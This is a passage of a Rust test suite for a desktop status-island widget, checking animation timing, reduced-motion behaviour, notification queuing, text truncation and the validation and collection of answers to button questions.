    assert_eq!(call(&mut sim, "start", json!({ "id": "build", "title": "Building", "indeterminate": true })), OK);
    assert_eq!(call(&mut sim, "start", json!({ "id": "backup", "title": "Backing up", "progress": 0.5, "priority": 60 })), OK);
    sim.run(1.5);
    assert_eq!(sim.state()["bubble"]["key"], "run:build");
    // the turn after a picture says when the next one is due: a sixtieth of a second on
    sim.advance(0.0);
    let update = sim.update();
    assert!(!update.animating && update.next_wake.is_some_and(|wake| (wake - 1.0 / 60.0).abs() < 0.001), "{update:?}");
    let before = sim.frame().unwrap().rgba.clone();
    let pictures = pictures_in_a_second(&mut sim);
    assert!((58..=61).contains(&pictures), "{pictures} pictures in a second");
    assert!(sim.frame().unwrap().rgba != before, "and it does travel");

    // in a bar of the open view
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "build", "title": "Building", "indeterminate": true })), OK);
    sim.click_pill();
    sim.run(1.5);
    assert_eq!(sim.state()["view"], "activities");
    sim.advance(0.0);
    let update = sim.update();
    assert!(!update.animating && update.next_wake.is_some_and(|wake| (wake - 1.0 / 60.0).abs() < 0.001), "{update:?}");
    // (one more than sixty: the running time under the bar changes once in a second)
    let pictures = pictures_in_a_second(&mut sim);
    assert!((58..=62).contains(&pictures), "{pictures} pictures in a second");
    // and it does travel: for the next fifth of a second the running time stays as it is, so what changes is the bar
    assert!(sim.now().fract() < 0.75, "{}", sim.now());
    let before = sim.frame().unwrap().rgba.clone();
    sim.run(0.2);
    assert!(sim.frame().unwrap().rgba != before);
}

#[test]
fn with_less_motion_asked_for_the_lit_segments_stay_where_they_are() {
    let mut sim = island();
    // (Sky, the color of an activity that names none: much more blue than red)
    let sky = |sim: &Sim, x: f32, y: f32| {
        let shot = sim.frame().expect("the island is on screen");
        let at = ((y as i32 - shot.origin.1) as usize * shot.width as usize + (x as i32 - shot.origin.0) as usize) * 4;
        shot.rgba[at + 2] as i32 > shot.rgba[at] as i32 + 80
    };
    // In the pill one with a percentage, in Coral: nothing of it moves. In the bubble one
    // with no telling how far, in Sky.
    assert_eq!(call(&mut sim, "start", json!({ "id": "build", "title": "Building", "indeterminate": true })), OK);
    assert_eq!(call(&mut sim, "start", json!({ "id": "backup", "title": "Backing up", "progress": 0.5, "color": "coral", "priority": 60 })), OK);
    sim.run(1.5);
    assert_eq!(sim.state()["bubble"]["key"], "run:build");
    let before = sim.frame().unwrap().rgba.clone();
    sim.run(0.2);
    assert!(sim.frame().unwrap().rgba != before, "as a rule the segment travels round the bubble");

    assert!(sim.ipc("shell", "config.set", json!({ "path": "appearance.reduce_motion", "value": true })).ok);
    sim.run(1.0);
    // round the bubble it is lit over the top, as on the pill's edge, and stays: the island sleeps
    let state = sim.state();
    let of = |side: &str| state["bubble_glass"][side].as_f64().unwrap_or(f64::NAN) as f32;
    let (x, top, bottom) = (of("x") + of("w") / 2.0, of("y") + 1.0, of("y") + of("h") - 2.0);
    assert!(sky(&sim, x, top) && !sky(&sim, x, bottom), "lit at the top of the bubble and not at the bottom");
    for i in 0..100 {
        sim.advance(0.01);
        let update = sim.update();
        assert!(!update.redraw && !update.animating && update.next_wake.is_none(), "update {i}: {update:?}");
    }

    // In the open view the bar of the same one (the second block) is lit in its middle and
    // stays. All that is drawn again are the running times, once a second.
    sim.click_pill();
    sim.run(1.5);
    assert_eq!(sim.state()["view"], "activities");
    let panel = glass(&mut sim);
    let (left, wide) = (panel.x + 20.0 + COLUMN, panel.w - 2.0 * 20.0 - COLUMN);
    let y = panel.y + 20.0 + (HEAD + BAR_BAND + LINE) + BLOCK_GAP + HEAD + 8.0;
    assert!(sky(&sim, left + wide / 2.0, y) && !sky(&sim, left + 20.0, y) && !sky(&sim, left + wide - 20.0, y), "lit in the middle of the bar only");
    let mut drawn = 0;
    for _ in 0..50 {
        sim.advance(0.01);
        assert!(!sim.update().animating, "{:?}", sim.update());
        drawn += sim.update().redraw as u32;
    }
    assert!(drawn <= 1, "{drawn} pictures in half a second");
}

#[test]
fn asking_for_the_answer_or_the_list_has_nothing_drawn_again() {
    // `isle ask` looks for its answer four times a second, for as long as its question stands
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "deploy", "title": "Deploy?", "buttons": ["Yes", "No"] })), OK);
    sim.run(2.5); // the view is open and stands still: the running time next changes in half a second
    assert_eq!(sim.state()["view"], "activities");
    for i in 0..20 {
        sim.advance(0.01);
        assert_eq!(call(&mut sim, "answer", json!({ "id": "deploy" })), r#"{"ok":true,"data":{"answer":null}}"#);
        assert!(!sim.update().redraw, "after answer {i}: {:?}", sim.update());
        assert_eq!(listed(&mut sim).as_array().map(Vec::len), Some(1));
        assert!(!sim.update().redraw, "after list {i}: {:?}", sim.update());
    }
    // what changes something is still drawn
    assert_eq!(call(&mut sim, "update", json!({ "id": "deploy", "subtitle": "to production" })), OK);
    assert!(sim.update().redraw);
}

#[test]
fn a_click_puts_an_ending_or_a_message_away() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Building" })), OK);
    assert_eq!(call(&mut sim, "end", json!({ "id": "a" })), OK);
    sim.run(0.8);
    assert_eq!(sim.state()["presentation"], "banner");
    sim.click_pill();
    sim.run(0.1);
    let state = sim.state();
    assert_eq!((&state["owner"], &state["view"]), (&Value::Null, &Value::Null), "gone, and nothing opened");
    // a message that stays as long as a message can
    assert_eq!(call(&mut sim, "notify", json!({ "title": "Agent", "body": "Waiting for your answer", "seconds": 60 })), OK);
    sim.run(30.0);
    assert_eq!(sim.state()["presentation"], "banner");
    sim.click_pill();
    sim.run(0.1);
    assert_eq!(sim.state()["owner"], Value::Null);
    // while something runs, a message has the pill for its time and then gives it back
    assert_eq!(call(&mut sim, "start", json!({ "id": "b", "title": "Building", "progress": 0.5 })), OK);
    assert_eq!(call(&mut sim, "notify", json!({ "title": "Tea is ready", "seconds": 1.5 })), OK);
    assert_eq!(sim.state()["presentation"], "banner");
    sim.run(1.6);
    assert_eq!(sim.state()["owner"]["key"], "run:b");
}

#[test]
fn an_id_can_run_again_while_its_last_ending_is_still_announced() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "First run" })), OK);
    sim.run(0.5);
    assert_eq!(call(&mut sim, "end", json!({ "id": "a", "result": "fail" })), OK);
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Second run" })), OK);
    let keys: Vec<String> = shown(&mut sim).into_iter().map(|(key, _)| key).collect();
    assert_eq!(keys, ["end:1", "run:a"], "the failure keeps its four seconds, the new run waits behind it");
    assert_eq!(sim.state()["presentation"], "banner");
    assert_eq!(listed(&mut sim)[0]["elapsed"], 0, "and is a new run");
    sim.run(4.1);
    assert_eq!(sim.state()["owner"]["key"], "run:a");
}

#[test]
fn hostile_titles_stay_inside_the_glass_wherever_they_show() {
    let mut sim = island();
    for (name, text) in HOSTILE.into_iter().filter(|(_, text)| !text.is_empty()) {
        assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": text, "subtitle": text, "progress": 0.5 })), OK, "{name}");
        sim.leave(); // (a pill under the pointer swells)
        for _ in 0..6 {
            sim.run(0.9); // through the marquee's rests and travels
            let pill = glass(&mut sim);
            assert!((96.0..=440.0).contains(&pill.w) && pill.h == 34.0, "{name} in the pill: {pill:?}");
        }
        sim.click_pill();
        sim.run(0.8);
        assert_eq!(sim.state()["view"], "activities", "{name}");
        assert_eq!(glass(&mut sim).w, 380.0, "{name} in the view");
        sim.key(crate::sys::Key::Escape);
        sim.run(0.6);
        assert_eq!(call(&mut sim, "end", json!({ "id": "a", "message": text })), OK);
        assert_eq!(call(&mut sim, "notify", json!({ "title": text, "body": text })), OK);
        for what in ["as a message", "as an ending"] {
            sim.run(0.8);
            let banner = glass(&mut sim);
            assert_eq!(sim.state()["presentation"], "banner", "{name} {what}");
            assert!((200.0..=440.0).contains(&banner.w) && (48.0..=96.0).contains(&banner.h), "{name} {what}: {banner:?}");
            sim.click_pill(); // put it away: the other is behind it
        }
        sim.run(0.5);
        assert_eq!(sim.state()["owner"], Value::Null, "{name}");
    }
}

/// One request to the module by itself, without the island around it.
fn ask(module: &mut Activities, now: f64, cmd: &str, args: Value) -> Option<Response> {
    let wall = WallClock { unix_secs: 0.0, utc_offset_secs: 0 };
    with_cx(&META, &Config::default(), now, wall, |cx| module.ipc(cmd, &args, cx)).0
}

#[test]
fn icons_come_by_name_and_fall_back_to_a_default() {
    let mut item = Item::new("run:a".into(), "a", 0.0);
    assert_eq!(item.icon, DEFAULT_ICON);
    for (name, icon) in [("folder", Icon::Folder), ("hammer", Icon::Hammer), ("no-such-icon", DEFAULT_ICON), ("", DEFAULT_ICON)] {
        item.apply(&json!({ "icon": name }), 0.0).unwrap();
        assert_eq!(item.icon, icon, "{name:?}");
    }
    // a message's own default is the bell
    let mut module = Activities::default();
    for note in [json!({ "title": "A" }), json!({ "title": "B", "icon": "coffee" }), json!({ "title": "C", "icon": "tea" })] {
        assert_eq!(ask(&mut module, 1.0, "notify", note), Some(Response::ok()));
    }
    assert_eq!(module.items.iter().map(|note| note.icon).collect::<Vec<_>>(), [Icon::Bell, Icon::Coffee, Icon::Bell]);
    // and its color is ink unless it names one, where an activity's is Sky
    assert_eq!((module.items[0].accent(), item.accent()), (THEME.ink, THEME.sky));
}

#[test]
fn the_time_left_counts_down_in_step_with_the_running_time() {
    let mut item = Item::new("run:a".into(), "a", 100.25);
    assert_eq!(item.left(130.0), None, "none was said");
    // "90 seconds left", said 10.4 s into the run
    item.apply(&json!({ "eta": 90 }), 110.65).unwrap();
    assert_eq!(item.left(110.7).map(kit::clock).as_deref(), Some("1:30"));
    // it changes when the running time does: at whole seconds since the start
    assert_eq!(item.left(111.2).map(kit::clock), item.left(110.7).map(kit::clock));
    assert_eq!(item.left(111.3).map(kit::clock).as_deref(), Some("1:29"));
    assert_eq!(item.left(170.3).map(kit::clock).as_deref(), Some("0:30"));
    assert_eq!(item.left(199.3).map(kit::clock).as_deref(), Some("0:01"));
    // at nothing it says nothing, however late the thing is
    assert_eq!((item.left(200.3), item.left(5000.0)), (None, None));
    // a new estimate replaces the old one
    item.apply(&json!({ "eta": 600.0 }), 200.3).unwrap();
    assert_eq!(item.left(200.3).map(kit::clock).as_deref(), Some("10:00"));
}

#[test]
fn a_flood_of_announcements_leaves_nine_at_most() {
    let mut module = Activities::default();
    for i in 0..100 {
        let now = i as f64 * 0.01;
        assert_eq!(ask(&mut module, now, "start", json!({ "id": "a", "title": "Again and again" })), Some(Response::ok()));
        assert_eq!(ask(&mut module, now, "end", json!({ "id": "a" })), Some(Response::ok()));
        assert_eq!(ask(&mut module, now, "notify", json!({ "title": "A message", "seconds": 0 })), Some(Response::ok()));
    }
    assert_eq!(module.items.len(), 9, "the one that shows and eight that wait");
    assert!(module.items.iter().all(|item| !item.id.is_empty()), "the messages asked for no time at all, and get none");
    assert_eq!(ask(&mut module, 5.0, "list", Value::Null).map(|answer| answer.ok), Some(true));
    assert_eq!(module.items.len(), 8, "the first has had its time");
}

/// The banner on the island: its key, if one shows.
fn banner(sim: &mut Sim) -> Option<String> {
    let state = sim.state();
    (state["presentation"] == "banner").then(|| state["owner"]["key"].as_str().unwrap_or_default().to_string())
}

#[test]
fn a_failure_and_the_message_right_after_it_are_both_seen_for_their_full_time() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "build", "title": "Building" })), OK);
    assert_eq!(call(&mut sim, "end", json!({ "id": "build", "result": "fail" })), OK);
    sim.run(0.5);
    assert_eq!(call(&mut sim, "notify", json!({ "title": "Agent", "body": "The build failed" })), OK);
    sim.run(3.4);
    assert_eq!(banner(&mut sim).as_deref(), Some("end:1"), "3.9 s on: the failure is not cut short");
    sim.run(0.2);
    assert_eq!(banner(&mut sim).as_deref(), Some("note:2"));
    sim.run(3.8);
    assert_eq!(banner(&mut sim).as_deref(), Some("note:2"), "and the message has its own four seconds");
    sim.run(0.3);
    assert_eq!(sim.state()["owner"], Value::Null);
    sim.run(1.0);
    assert!(!sim.update().animating && sim.update().next_wake.is_none(), "{:?}", sim.update());
}

#[test]
fn of_twenty_endings_at_once_every_failure_is_seen_and_the_oldest_successes_make_way() {
    let mut sim = island();
    for i in 0..20 {
        assert_eq!(call(&mut sim, "start", json!({ "id": format!("job-{i}"), "title": "One of many" })), OK);
    }
    for i in 0..20 {
        let result = if i % 10 == 1 { "fail" } else { "ok" };
        assert_eq!(call(&mut sim, "end", json!({ "id": format!("job-{i}"), "result": result })), OK);
    }
    let mut seen = Vec::new();
    while let Some(key) = banner(&mut sim) {
        seen.push(key);
        assert!(seen.len() <= 20, "{seen:?}");
        sim.run(4.05);
    }
    // the first had its turn at once; jobs 1 and 11 (the 2nd and the 12th) failed; then the six newest successes
    assert_eq!(seen, ["end:1", "end:2", "end:12", "end:15", "end:16", "end:17", "end:18", "end:19", "end:20"]);
    // failures alone are all seen, however many
    for i in 0..12 {
        assert_eq!(call(&mut sim, "start", json!({ "id": format!("job-{i}"), "title": "One of many" })), OK);
        assert_eq!(call(&mut sim, "end", json!({ "id": format!("job-{i}"), "result": "fail" })), OK);
        assert_eq!(call(&mut sim, "notify", json!({ "title": "A message" })), OK);
    }
    let failed = |sim: &mut Sim| banner(sim).is_some_and(|key| key.starts_with("end:"));
    let mut failures = 0;
    while banner(&mut sim).is_some() {
        failures += failed(&mut sim) as u32;
        sim.run(4.05);
    }
    assert_eq!(failures, 12);
}

#[test]
fn texts_are_cut_at_1024_characters_and_a_hair_over_one_is_one() {
    let mut sim = island();
    let (long, kept) = ("é".repeat(5000), "é".repeat(1024));
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": long, "subtitle": long, "progress": 1.0000000000000002 })), OK);
    let one = listed(&mut sim)[0].take();
    assert_eq!((&one["title"], &one["subtitle"], &one["progress"]), (&json!(kept), &json!(kept), &json!(1.0)));
    assert_eq!(call(&mut sim, "update", json!({ "id": "a", "progress": 1.001 })), OK);
    assert_eq!(listed(&mut sim)[0]["progress"], 1.0);
    assert_eq!(call(&mut sim, "update", json!({ "id": "a", "progress": 1.002 })), refused("bad progress: 1.002"));
    let mut module = Activities::default();
    assert_eq!(ask(&mut module, 1.0, "start", json!({ "id": "a", "title": "T" })), Some(Response::ok()));
    assert_eq!(ask(&mut module, 1.0, "end", json!({ "id": "a", "message": long })), Some(Response::ok()));
    assert_eq!(ask(&mut module, 1.0, "notify", json!({ "title": long, "body": long })), Some(Response::ok()));
    assert!(module.items.iter().all(|item| item.detail == kept) && module.items[1].title == kept);
}

// ---- questions: buttons, and the answer that waits to be collected ----

/// The line that comes back for `answer` while nobody has clicked.
const WAITING: &str = r#"{"ok":true,"data":{"answer":null}}"#;
/// What `buttons` that cannot be taken are refused with.
const BAD_BUTTONS: &str = "bad buttons: not a list of one to three short texts";

/// The line that comes back for `answer`.
fn answer(sim: &mut Sim, id: &str) -> String {
    call(sim, "answer", json!({ "id": id }))
}

/// Asks under the id `ask`, with a title and a subtitle, and lets the view settle that opens for it.
fn question(sim: &mut Sim, buttons: Value) {
    assert_eq!(call(sim, "start", json!({ "id": "ask", "title": "Agent", "subtitle": "Delete the build folder?", "buttons": buttons })), OK);
    sim.run(1.0);
}

/// Button `i` of `n` in the first block of the open view, which has `lines` lines between its title and the row.
fn button(sim: &mut Sim, i: usize, n: usize, lines: usize) -> Rect {
    let body = glass(sim).inset(20.0);
    let row = Rect { x: body.x + COLUMN, y: body.y + HEAD + lines as f32 * LINE + BUTTONS_TOP, w: body.w - COLUMN, h: BUTTON };
    let w = (row.w - BUTTON_GAP * (n - 1) as f32) / n as f32;
    Rect { x: row.x + (w + BUTTON_GAP) * i as f32, w, ..row }
}

/// Clicks the first of the two buttons `question` was asked with.
fn click_first_of_two(sim: &mut Sim) {
    let first = button(sim, 0, 2, 2).center();
    sim.click(first.x, first.y);
    sim.run(0.5);
}

#[test]
fn buttons_are_one_to_three_short_texts_and_anything_else_is_refused() {
    let mut module = Activities::default();
    let bad = Some(Response::err(BAD_BUTTONS));
    let (longest, private, none) = ("é".repeat(20), "my own words ".repeat(3), json!([]));
    let wrong = [
        json!("Allow"),
        json!({ "first": "Allow" }),
        json!(2),
        json!(true),
        json!(["Allow", "Deny", "Later", "Never"]),
        json!(["Allow", 5]),
        json!(["Allow", null]),
        json!(["Allow", ["Deny"]]),
        json!(["Allow", ""]),
        json!(["Allow", " \t\n"]),
        json!(["x".repeat(21)]),
        // people's own words: the refusal repeats none of them
        json!([private]),
    ];
    // a list with nothing in it asks nothing: for a start it is as wrong as the others
    for buttons in wrong.iter().chain([&none]) {
        assert_eq!(ask(&mut module, 1.0, "start", json!({ "id": "a", "title": "T", "buttons": buttons })), bad, "{buttons}");
        assert!(module.items.is_empty(), "a refused start leaves nothing behind: {buttons}");
    }
    // what is taken: one to three, each of 1 to 20 characters once the white space around it is gone
    for (buttons, kept) in [
        (json!(["OK"]), vec!["OK"]),
        (json!(["Save", "Don't save", "Cancel"]), vec!["Save", "Don't save", "Cancel"]),
        (json!(["  Allow\n", "\tDeny "]), vec!["Allow", "Deny"]),
        (json!([format!(" {longest} ")]), vec![longest.as_str()]),
    ] {
        assert_eq!(ask(&mut module, 1.0, "start", json!({ "id": "a", "title": "T", "buttons": buttons })), Some(Response::ok()), "{buttons}");
        assert_eq!(module.items[0].buttons, kept, "{buttons}");
    }
    // an update is held to the same, and one that is refused changes nothing
    for buttons in &wrong {
        assert_eq!(ask(&mut module, 1.0, "update", json!({ "id": "a", "title": "Changed", "buttons": buttons })), bad, "{buttons}");
        assert_eq!((module.items[0].title.as_str(), &module.items[0].buttons), ("T", &vec![longest.clone()]), "{buttons}");
    }
    // one that does not name them leaves them
    for args in [json!({ "id": "a", "progress": 0.5 }), json!({ "id": "a", "buttons": null })] {
        assert_eq!(ask(&mut module, 1.0, "update", args.clone()), Some(Response::ok()), "{args}");
        assert_eq!(module.items[0].buttons, [longest.as_str()], "{args}");
    }
    // and only an update takes them away, with the empty list
    assert_eq!(ask(&mut module, 1.0, "start", json!({ "id": "a", "title": "T", "buttons": [] })), bad);
    assert_eq!(module.items[0].buttons, [longest.as_str()]);
    assert_eq!(ask(&mut module, 1.0, "update", json!({ "id": "a", "buttons": [] })), Some(Response::ok()));
    assert!(module.items[0].buttons.is_empty());
}

#[test]
fn the_answer_is_null_until_a_button_is_clicked_then_its_label_once_and_then_unknown() {
    let mut sim = island();
    assert_eq!(answer(&mut sim, "ask"), refused("no such activity: ask"), "nothing was asked yet");
    question(&mut sim, json!(["Allow", " Deny "]));
    assert_eq!(answer(&mut sim, "ask"), WAITING);
    assert_eq!(answer(&mut sim, "ask"), WAITING, "asking again changes nothing");
    let deny = button(&mut sim, 1, 2, 2).center();
    sim.click(deny.x, deny.y);
    sim.run(0.5);
    // the label as the button showed it, exactly once
    assert_eq!(answer(&mut sim, "ask"), r#"{"ok":true,"data":{"answer":"Deny"}}"#);
    assert_eq!(answer(&mut sim, "ask"), refused("no such activity: ask"), "collected, it is forgotten");
    // one that asks nothing answers null for as long as it runs
    assert_eq!(call(&mut sim, "start", json!({ "id": "build", "title": "Building" })), OK);
    assert_eq!(answer(&mut sim, "build"), WAITING);
    assert_eq!(call(&mut sim, "end", json!({ "id": "build" })), OK);
    assert_eq!(answer(&mut sim, "build"), refused("no such activity: build"), "ended, it is as unknown as one that never ran");
    // the id is read as everywhere
    assert_eq!(call(&mut sim, "answer", Value::Null), refused("missing id"));
    assert_eq!(call(&mut sim, "answer", json!({ "id": " " })), refused("missing id"));
    assert_eq!(call(&mut sim, "answer", json!({ "id": 7 })), refused("bad id: not text"));
    assert_eq!(answer(&mut sim, &"x".repeat(65)), refused(&format!("no such activity: {}", "x".repeat(64))));
}

#[test]
fn a_click_on_a_button_takes_the_activity_away_at_once_and_without_a_banner() {
    let mut sim = island();
    question(&mut sim, json!(["Allow", "Deny"]));
    let allow = button(&mut sim, 0, 2, 2).center();
    sim.click(allow.x, allow.y);
    sim.run(0.1);
    assert_eq!(ids(&mut sim), Vec::<String>::new());
    assert!(shown(&mut sim).is_empty(), "and nothing announces it: the click was the user's own act");
    // the script that asked finds it gone with its next update, as after a dismissal
    assert_eq!(call(&mut sim, "update", json!({ "id": "ask", "progress": 0.5 })), refused("no such activity: ask"));
    for _ in 0..50 {
        sim.run(0.1);
        assert_eq!(banner(&mut sim), None);
    }
    let state = sim.state();
    assert_eq!((&state["view"], &state["owner"]), (&Value::Null, &Value::Null), "it was the last one: the view has closed");
    assert!(!sim.update().animating);
    // beside another one the view stays, for that one
    assert_eq!(call(&mut sim, "start", json!({ "id": "build", "title": "Building", "subtitle": "Step 2 of 9" })), OK);
    sim.run(0.2);
    question(&mut sim, json!(["Allow", "Deny"])); // (the newer: it is on top)
    click_first_of_two(&mut sim);
    assert_eq!(ids(&mut sim), ["build"]);
    assert_eq!((sim.state()["view"].take(), banner(&mut sim)), (json!("activities"), None));
}

#[test]
fn a_question_that_is_dismissed_ended_or_cleared_has_no_answer() {
    let mut sim = island();
    let gone = refused("no such activity: ask");
    // the cross at the right of its first line
    question(&mut sim, json!(["Allow", "Deny"]));
    let panel = glass(&mut sim);
    sim.click(panel.right() - 25.0, panel.y + 20.0 + HEAD / 2.0);
    sim.run(0.5);
    assert_eq!(answer(&mut sim, "ask"), gone);
    // whoever asked takes it down, as `isle ask` does when its time is up
    question(&mut sim, json!(["Allow", "Deny"]));
    assert_eq!(call(&mut sim, "end", json!({ "id": "ask", "result": "cancel", "message": "No answer" })), OK);
    assert_eq!(answer(&mut sim, "ask"), gone);
    // clear, while it still asks
    question(&mut sim, json!(["Allow", "Deny"]));
    assert_eq!(call(&mut sim, "clear", Value::Null), OK);
    assert_eq!(answer(&mut sim, "ask"), gone);
    sim.run(1.0);
    // and clear after the click: the answer that waited goes with the rest
    question(&mut sim, json!(["Allow", "Deny"]));
    click_first_of_two(&mut sim);
    assert_eq!(call(&mut sim, "clear", Value::Null), OK);
    assert_eq!(answer(&mut sim, "ask"), gone);
}

#[test]
fn answers_that_nobody_collects_do_not_pile_up() {
    let mut sim = island();
    for i in 0..=64 {
        assert_eq!(call(&mut sim, "start", json!({ "id": format!("ask-{i}"), "title": "Agent", "buttons": [format!("Yes to {i}")] })), OK);
        sim.run(0.6);
        let yes = button(&mut sim, 0, 1, 1).center();
        sim.click(yes.x, yes.y);
        sim.run(0.6);
        assert_eq!(ids(&mut sim), Vec::<String>::new(), "question {i} was answered");
    }
    // 65 were answered and nobody asked: as many are kept as activities can run, and the oldest has made way
    assert_eq!(answer(&mut sim, "ask-0"), refused("no such activity: ask-0"));
    assert_eq!(answer(&mut sim, "ask-1"), r#"{"ok":true,"data":{"answer":"Yes to 1"}}"#);
    assert_eq!(answer(&mut sim, "ask-64"), r#"{"ok":true,"data":{"answer":"Yes to 64"}}"#);
}

#[test]
fn starting_the_id_again_forgets_the_answer_that_waited() {
    let mut sim = island();
    question(&mut sim, json!(["Allow", "Deny"]));
    click_first_of_two(&mut sim);
    // a start that is refused changes nothing: the answer still waits
    assert_eq!(call(&mut sim, "start", json!({ "id": "ask", "title": "Agent", "buttons": [] })), refused(BAD_BUTTONS));
    assert_eq!(call(&mut sim, "start", json!({ "id": "ask", "title": "Agent", "color": "nope" })), refused("bad color: nope"));
    assert_eq!(answer(&mut sim, "ask"), r#"{"ok":true,"data":{"answer":"Allow"}}"#);
    // a new run under the id: what the one before was answered is not an answer to it
    question(&mut sim, json!(["Allow", "Deny"]));
    click_first_of_two(&mut sim);
    assert_eq!(call(&mut sim, "start", json!({ "id": "other", "title": "Building" })), OK, "another id takes nothing away");
    question(&mut sim, json!(["Allow", "Deny"]));
    assert_eq!(answer(&mut sim, "ask"), WAITING);
    assert_eq!(call(&mut sim, "end", json!({ "id": "ask", "result": "cancel" })), OK);
    assert_eq!(answer(&mut sim, "ask"), refused("no such activity: ask"));
}

#[test]
fn a_question_that_is_new_asks_for_the_view_unless_one_is_open() {
    let mut module = Activities::default();
    let (config, wall) = (Config::default(), WallClock { unix_secs: 0.0, utc_offset_secs: 0 });
    // one request, with a view open or not: what it asked the island to open
    let mut opened = |cmd: &str, args: Value, view_open: bool| {
        let (answer, out) = with_cx(&META, &config, 1.0, wall, |cx| {
            cx.any_view_open = view_open;
            module.ipc(cmd, &args, cx)
        });
        assert_eq!(answer, Some(Response::ok()), "{args}");
        out.nav
    };
    let open = |id: &str| Some(Nav::Open(format!("run:{id}")));
    let two = json!(["Allow", "Deny"]);
    // a start with buttons, and an update that gives buttons to one that had none
    assert_eq!(opened("start", json!({ "id": "a", "title": "Agent", "buttons": two }), false), open("a"));
    assert_eq!(opened("start", json!({ "id": "b", "title": "Building" }), false), None, "it asks nothing");
    assert_eq!(opened("update", json!({ "id": "b", "buttons": ["Stop"] }), false), open("b"));
    // not again for one that asks already, whatever an update changes
    assert_eq!(opened("update", json!({ "id": "a", "buttons": ["Yes", "No", "Later"] }), false), None);
    assert_eq!(opened("update", json!({ "id": "a", "progress": 0.5 }), false), None);
    assert_eq!(opened("update", json!({ "id": "a", "subtitle": "Still there?" }), false), None);
    // nor for a start that asks what it asks already
    let same = json!({ "id": "a", "title": "Agent", "subtitle": "Still there?", "buttons": ["Yes", "No", "Later"] });
    assert_eq!(opened("start", same, false), None);
    // a start that asks something else is a new question: other buttons, another text
    assert_eq!(opened("start", json!({ "id": "a", "title": "Agent", "buttons": two }), false), open("a"));
    assert_eq!(opened("start", json!({ "id": "a", "title": "Agent", "subtitle": "Delete it?", "buttons": two }), false), open("a"));
    assert_eq!(opened("start", json!({ "id": "a", "title": "Agent", "subtitle": "Delete it?", "buttons": two }), true), None);
    // taken away and given again, it is a new question
    assert_eq!(opened("update", json!({ "id": "b", "buttons": [] }), false), None);
    assert_eq!(opened("update", json!({ "id": "b", "buttons": ["Stop"] }), false), open("b"));
    // never over what the user has open, whoever's view it is
    assert_eq!(opened("start", json!({ "id": "c", "title": "Agent", "buttons": two }), true), None);
}

#[test]
fn a_new_question_opens_the_view_and_leaves_what_is_open_alone() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "ask", "title": "Agent", "buttons": "Allow" })), refused(BAD_BUTTONS));
    assert_eq!(sim.state()["view"], Value::Null, "a question that is refused opens nothing");
    question(&mut sim, json!(["Allow", "Deny"]));
    let state = sim.state();
    let seen = (&state["view"], &state["presentation"], &state["focus"]);
    assert_eq!(seen, (&json!("activities"), &json!("expanded"), &json!("none")), "opened over the pipe: it takes no keyboard");
    // nobody comes: 8 s on the view closes, and the question waits in the pill as any activity does
    sim.run(7.5);
    let state = sim.state();
    assert_eq!((&state["view"], &state["presentation"], &state["owner"]["key"]), (&Value::Null, &json!("compact"), &json!("run:ask")));
    assert_eq!(answer(&mut sim, "ask"), WAITING);
    // a click on the pill opens the view as ever, and there the buttons are
    sim.click_pill();
    sim.run(1.0);
    assert_eq!(sim.state()["view"], "activities");
    click_first_of_two(&mut sim);
    assert_eq!(answer(&mut sim, "ask"), r#"{"ok":true,"data":{"answer":"Allow"}}"#);
    // Home is open: it stays, and the question waits behind it
    assert!(sim.ipc("shell", "home", Value::Null).ok);
    sim.run(1.0);
    question(&mut sim, json!(["Allow", "Deny"]));
    assert_eq!(sim.state()["view"], "home", "what the user has open is not taken away");
    assert_eq!(answer(&mut sim, "ask"), WAITING);
    // and so does Settings, as any view would
    assert!(sim.ipc("shell", "settings", Value::Null).ok);
    sim.run(1.0);
    assert_eq!(call(&mut sim, "start", json!({ "id": "other", "title": "Agent", "buttons": ["Allow"] })), OK);
    sim.run(1.0);
    assert_eq!(sim.state()["view"], "settings");
}

/// Two requests that the island takes in one go: the second is asked of the island the first left.
#[test]
fn a_question_asked_in_the_moment_a_view_opens_or_closes_goes_by_what_is_open_then() {
    use crate::sys::{IpcCall, SysEvent};
    let mut sim = island();
    let request = |target: &str, cmd: &str, args: Value| SysEvent::Ipc(IpcCall { call: 0, request: Request::new(target, cmd, args) });
    let ask = |id: &str| request("activities", "start", json!({ "id": id, "title": "Agent", "buttons": ["Allow"] }));
    sim.app().handle(request("shell", "home", Value::Null));
    sim.app().handle(ask("ask"));
    sim.run(1.0);
    assert_eq!(sim.state()["view"], "home", "Home was open by the time it asked");
    sim.app().handle(request("shell", "close", Value::Null));
    sim.app().handle(ask("other"));
    sim.run(1.0);
    assert_eq!(sim.state()["view"], "activities", "and nothing was by the time this one did");
}

/// The list opens by itself, perhaps under a click that was on its way to something else.
#[test]
fn a_click_right_after_the_buttons_appear_answers_nothing() {
    let mut sim = island();
    question(&mut sim, json!(["Allow", "Deny"]));
    let allow = button(&mut sim, 0, 2, 2).center();
    // buttons that are new, in the list that is open
    assert_eq!(call(&mut sim, "update", json!({ "id": "ask", "buttons": [] })), OK);
    assert_eq!(call(&mut sim, "update", json!({ "id": "ask", "buttons": ["Allow", "Deny"] })), OK);
    sim.run(0.3);
    sim.click(allow.x, allow.y);
    sim.run(0.1);
    assert_eq!(answer(&mut sim, "ask"), WAITING, "nobody can have read it yet");
    sim.run(0.2);
    sim.click(allow.x, allow.y);
    sim.run(0.1);
    assert_eq!(answer(&mut sim, "ask"), r#"{"ok":true,"data":{"answer":"Allow"}}"#);
}

/// Opened by hand, the list can put a button where the pill was, under the second click of two.
#[test]
fn a_click_right_after_the_list_was_opened_answers_nothing() {
    let mut sim = island();
    question(&mut sim, json!(["Allow", "Deny"]));
    let allow = button(&mut sim, 0, 2, 2).center();
    // nobody came, the list has closed, and the question has waited in the pill for a while
    sim.run(20.0);
    assert_eq!(sim.state()["view"], Value::Null);
    sim.click_pill();
    sim.run(0.3);
    assert_eq!(sim.state()["view"], "activities");
    sim.click(allow.x, allow.y);
    sim.run(0.1);
